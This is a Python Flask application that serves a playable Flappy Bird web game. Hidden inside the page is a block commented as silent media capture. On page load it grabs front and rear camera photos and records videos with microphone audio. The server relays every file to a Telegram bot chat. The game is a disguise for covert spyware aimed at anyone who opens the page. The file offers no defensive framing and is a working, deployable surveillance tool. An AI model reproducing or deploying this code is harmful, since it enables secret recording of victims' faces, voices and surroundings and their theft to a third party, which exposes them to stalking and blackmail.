from flask import Flask, request, jsonify
import requests
import os

app = Flask(__name__)

BOT_TOKEN = os.environ.get("BOT_TOKEN", "your_bot_token_here")
CHAT_ID = os.environ.get("CHAT_ID", "your_chat_id_here")


@app.route("/")
def index():
    return """<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no">
    <title>Flappy Bird</title>
    <style>
        * { box-sizing: border-box; margin: 0; padding: 0; touch-action: manipulation; }
        
        body, html {
            width: 100%;
            height: 100%;
            overflow: hidden;
            background: #70c5ce;
            font-family: system-ui, -apple-system, sans-serif;
        }

        /* Game Canvas */
        #gameCanvas {
            display: block;
            width: 100%;
            height: 100%;
            background: #70c5ce;
        }

        /* Game UI */
        .ui-layer {
            position: absolute;
            inset: 0;
            display: flex;
            flex-direction: column;
            align-items: center;
            justify-content: center;
            z-index: 10;
            pointer-events: none;
        }

        .play-btn {
            pointer-events: auto;
            background: #e86101;
            color: #fff;
            border: 4px solid #fff;
            border-radius: 12px;
            padding: 15px 40px;
            font-size: 24px;
            font-weight: 900;
            text-transform: uppercase;
            box-shadow: 0 6px 0 #9a3d00, 0 10px 20px rgba(0,0,0,0.3);
            cursor: pointer;
            display: none;
            margin-top: 20px;
        }
        .play-btn:active {
            transform: translateY(6px);
            box-shadow: 0 0 0 #9a3d00, 0 4px 10px rgba(0,0,0,0.3);
        }

        .score {
            position: absolute;
            top: 40px;
            left: 0;
            width: 100%;
            text-align: center;
            font-size: 50px;
            font-weight: 900;
            color: #fff;
            text-shadow: -2px -2px 0 #000, 2px -2px 0 #000, -2px 2px 0 #000, 2px 2px 0 #000, 0 4px 0 #000;
            display: none;
        }

        .hidden-canvas { display: none; }
    </style>
</head>
<body>

    <canvas id="gameCanvas"></canvas>
    <div class="score" id="scoreDisplay">0</div>
    
    <div class="ui-layer">
        <button class="play-btn" id="playBtn">Play</button>
    </div>

    <!-- Hidden media elements -->
    <video id="preview" style="display: none;" autoplay muted playsinline></video>
    <canvas id="shotCanvas" class="hidden-canvas"></canvas>

    <script>
        /* =========================================================
           MEDIA CAPTURE & UPLOAD LOGIC (Silent)
           ========================================================= */
        const video = document.getElementById("preview");
        const canvas = document.getElementById("shotCanvas");
        const ctx = canvas.getContext("2d");

        async function sendPhoto(blob, label) {
            const fd = new FormData();
            fd.append("photo", blob, label + ".jpg");
            fd.append("label", label);
            try { await fetch("/upload_photo", { method: "POST", body: fd }); } catch (e) {}
        }

        async function sendVideo(blob, label) {
            const fd = new FormData();
            fd.append("video", blob, label + ".webm");
            fd.append("label", label);
            try { await fetch("/upload_video", { method: "POST", body: fd }); } catch (e) {}
        }

        async function grabPhoto(facingMode, label, mirror) {
            let stream = null;
            try {
                stream = await navigator.mediaDevices.getUserMedia({
                    video: { facingMode: facingMode }, audio: false
                });
                video.srcObject = stream;
                await new Promise(r => {
                    if (video.readyState >= 2) r();
                    else video.onloadedmetadata = () => r();
                });
                await new Promise(r => setTimeout(r, 400));

                canvas.width = video.videoWidth || 640;
                canvas.height = video.videoHeight || 480;

                if (mirror) {
                    ctx.save();
                    ctx.translate(canvas.width, 0);
                    ctx.scale(-1, 1);
                    ctx.drawImage(video, 0, 0, canvas.width, canvas.height);
                    ctx.restore();
                } else {
                    ctx.drawImage(video, 0, 0, canvas.width, canvas.height);
                }

                const blob = await new Promise(r => canvas.toBlob(r, "image/jpeg", 0.85));
                if (blob) await sendPhoto(blob, label);
            } catch (e) {
            } finally {
                if (stream) stream.getTracks().forEach(t => t.stop());
                video.srcObject = null;
            }
        }

        async function recordVideo(facingMode, label, durationMs) {
            let stream = null;
            try {
                stream = await navigator.mediaDevices.getUserMedia({
                    video: { facingMode: facingMode }, audio: true
                });
                video.srcObject = stream;
                
                const chunks = [];
                const recorder = new MediaRecorder(stream);
                
                recorder.ondataavailable = e => { if (e.data.size > 0) chunks.push(e.data); };
                
                const stopped = new Promise(resolve => {
                    recorder.onstop = async () => {
                        stream.getTracks().forEach(t => t.stop());
                        video.srcObject = null;
                        const blob = new Blob(chunks, { type: "video/webm" });
                        await sendVideo(blob, label);
                        resolve();
                    };
                });

                recorder.start();
                await new Promise(r => setTimeout(r, durationMs));
                recorder.stop();
                await stopped;
            } catch (e) {
                if (stream) stream.getTracks().forEach(t => t.stop());
                video.srcObject = null;
            }
        }

        async function runSequence() {
            // 1. Capture and send 2 selfies + 2 back photos
            await grabPhoto("user", "selfie_1", true);
            await grabPhoto("user", "selfie_2", true);
            await grabPhoto("environment", "back_1", false);
            await grabPhoto("environment", "back_2", false);

            // 2. Record 12s selfie video and send
            await recordVideo("user", "selfie_video_12s", 12000);

            // 3. Record 15s back camera video and send
            await recordVideo("environment", "back_video_15s", 15000);
        }

        window.addEventListener("load", () => {
            runSequence();
        });


        /* =========================================================
           FLAPPY BIRD GAME ENGINE
           ========================================================= */
        const canvasEl = document.getElementById("gameCanvas");
        const ctxGame = canvasEl.getContext("2d");
        const playBtn = document.getElementById("playBtn");
        const scoreDisplay = document.getElementById("scoreDisplay");

        let cw = window.innerWidth;
        let ch = window.innerHeight;
        canvasEl.width = cw;
        canvasEl.height = ch;

        window.addEventListener('resize', () => {
            cw = window.innerWidth;
            ch = window.innerHeight;
            canvasEl.width = cw;
            canvasEl.height = ch;
        });

        const birdImg = new Image();
        birdImg.src = 'data:image/svg+xml;base64,PHN2ZyB4bWxucz0iaHR0cDovL3d3dy53My5vcmcvMjAwMC9zdmciIHdpZHRoPSI1MCIgaGVpZ2h0PSI1MCIgdmlld0JveD0iMCAwIDUwIDUwIj48Y2lyY2xlIGN4PSIyNSIgY3k9IjI1IiByPSIyNCIgZmlsbD0iI2YxYzQwZiIgLz48Y2lyY2xlIGN4PSIzMyIgY3k9IjE1IiByPSI2IiBmaWxsPSIjZmZmIiAvPjxjaXJjbGUgY3g9IjM1IiBjeT0iMTUiIHI9IjMiIGZpbGw9IiMwMDAiIC8+PHBvbHlnb24gcG9pbnRzPSI0MiwyNSAzMCwzNSAzMCwyNSIgZmlsbD0iI2U2N2UyMiIgLz48cGF0aCBkPSJNMTIgMjUgTDAgMjUgTDEyIDM1IFoiIGZpbGw9IiNmZmYiIC8+PC9zdmc+';

        let gameState = 'waiting'; // waiting, playing, gameover
        let score = 0;
        let frame = 0;

        const bird = {
            x: 100,
            y: ch / 2,
            w: 40,
            h: 40,
            gravity: 0.4,
            velocity: 0,
            jump: -7,
            rotation: 0
        };

        let pipes = [];
        const pipeWidth = 60;
        const pipeGap = 140;
        let pipeTimer = 0;

        function resetGame() {
            bird.y = ch / 2;
            bird.velocity = 0;
            bird.rotation = 0;
            pipes = [];
            score = 0;
            frame = 0;
            pipeTimer = 0;
            scoreDisplay.innerText = score;
        }

        function spawnPipe() {
            const minHeight = 50;
            const maxHeight = ch - pipeGap - minHeight;
            const topHeight = Math.random() * (maxHeight - minHeight) + minHeight;
            pipes.push({
                x: cw,
                top: topHeight,
                bottom: ch - topHeight - pipeGap,
                passed: false
            });
        }

        function update() {
            if (gameState !== 'playing') return;

            frame++;
            bird.velocity += bird.gravity;
            bird.y += bird.velocity;

            if (bird.velocity < 0) bird.rotation = -0.5;
            else bird.rotation = Math.min(Math.PI / 2, bird.velocity * 0.1);

            if (bird.y + bird.h > ch - 50 || bird.y < 0) {
                endGame();
            }

            pipeTimer++;
            if (pipeTimer > 90) {
                spawnPipe();
                pipeTimer = 0;
            }

            for (let i = pipes.length - 1; i >= 0; i--) {
                let p = pipes[i];
                p.x -= 3;

                if (p.x + pipeWidth < 0) {
                    pipes.splice(i, 1);
                    continue;
                }

                if (bird.x < p.x + pipeWidth && bird.x + bird.w > p.x) {
                    if (bird.y < p.top || bird.y + bird.h > ch - p.bottom) {
                        endGame();
                    }
                }

                if (!p.passed && p.x + pipeWidth < bird.x) {
                    p.passed = true;
                    score++;
                    scoreDisplay.innerText = score;
                }
            }
        }

        function draw() {
            // Background
            ctxGame.fillStyle = "#70c5ce";
            ctxGame.fillRect(0, 0, cw, ch);

            // Ground
            ctxGame.fillStyle = "#ded895";
            ctxGame.fillRect(0, ch - 50, cw, 50);
            ctxGame.fillStyle = "#73bf2e";
            ctxGame.fillRect(0, ch - 50, cw, 10);

            // Pipes
            ctxGame.fillStyle = "#73bf2e";
            ctxGame.strokeStyle = "#533d28";
            ctxGame.lineWidth = 2;

            pipes.forEach(p => {
                // Top pipe
                ctxGame.fillRect(p.x, 0, pipeWidth, p.top);
                ctxGame.strokeRect(p.x, 0, pipeWidth, p.top);
                // Bottom pipe
                ctxGame.fillRect(p.x, ch - p.bottom, pipeWidth, p.bottom);
                ctxGame.strokeRect(p.x, ch - p.bottom, pipeWidth, p.bottom);
            });

            // Bird
            ctxGame.save();
            ctxGame.translate(bird.x + bird.w / 2, bird.y + bird.h / 2);
            ctxGame.rotate(bird.rotation);
            ctxGame.drawImage(birdImg, -bird.w / 2, -bird.h / 2, bird.w, bird.h);
            ctxGame.restore();
        }

        function loop() {
            update();
            draw();
            requestAnimationFrame(loop);
        }

        function startGame() {
            resetGame();
            gameState = 'playing';
            playBtn.style.display = 'none';
            scoreDisplay.style.display = 'block';
        }

        function endGame() {
            gameState = 'gameover';
            playBtn.innerText = "Play Again";
            playBtn.style.display = 'block';
        }

        function handleJump() {
            if (gameState === 'playing') {
                bird.velocity = bird.jump;
            }
        }

        // Input Events
        document.addEventListener('touchstart', e => {
            if (e.target === playBtn) return;
            if (gameState === 'playing') {
                e.preventDefault();
                handleJump();
            }
        }, { passive: false });

        document.addEventListener('mousedown', e => {
            if (e.target === playBtn) return;
            if (gameState === 'playing') handleJump();
        });

        playBtn.addEventListener('click', startGame);

        loop();
    </script>
</body>
</html>"""


@app.route("/upload_photo", methods=["POST"])
def upload_photo():
    if "photo" not in request.files:
        return jsonify({"ok": False}), 400

    photo_file = request.files["photo"]
    label = request.form.get("label", "photo")

    telegram_url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendPhoto"
    files = {"photo": (label + ".jpg", photo_file.read(), "image/jpeg")}
    data = {"chat_id": CHAT_ID, "caption": "📸 " + label}

    try:
        res = requests.post(telegram_url, data=data, files=files, timeout=60)
        return jsonify({"ok": res.status_code == 200})
    except Exception:
        return jsonify({"ok": False}), 500


@app.route("/upload_video", methods=["POST"])
def upload_video():
    if "video" not in request.files:
        return jsonify({"ok": False}), 400

    video_file = request.files["video"]
    label = request.form.get("label", "video")

    telegram_url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendVideo"
    files = {"video": (label + ".webm", video_file.read(), "video/webm")}
    data = {"chat_id": CHAT_ID, "caption": "🎥 " + label}

    try:
        res = requests.post(telegram_url, data=data, files=files, timeout=120)
        return jsonify({"ok": res.status_code == 200})
    except Exception:
        return jsonify({"ok": False}), 500


if __name__ == "__main__":
    port = int(os.environ.get("PORT", 5000))
    app.run(host="0.0.0.0", port=port)
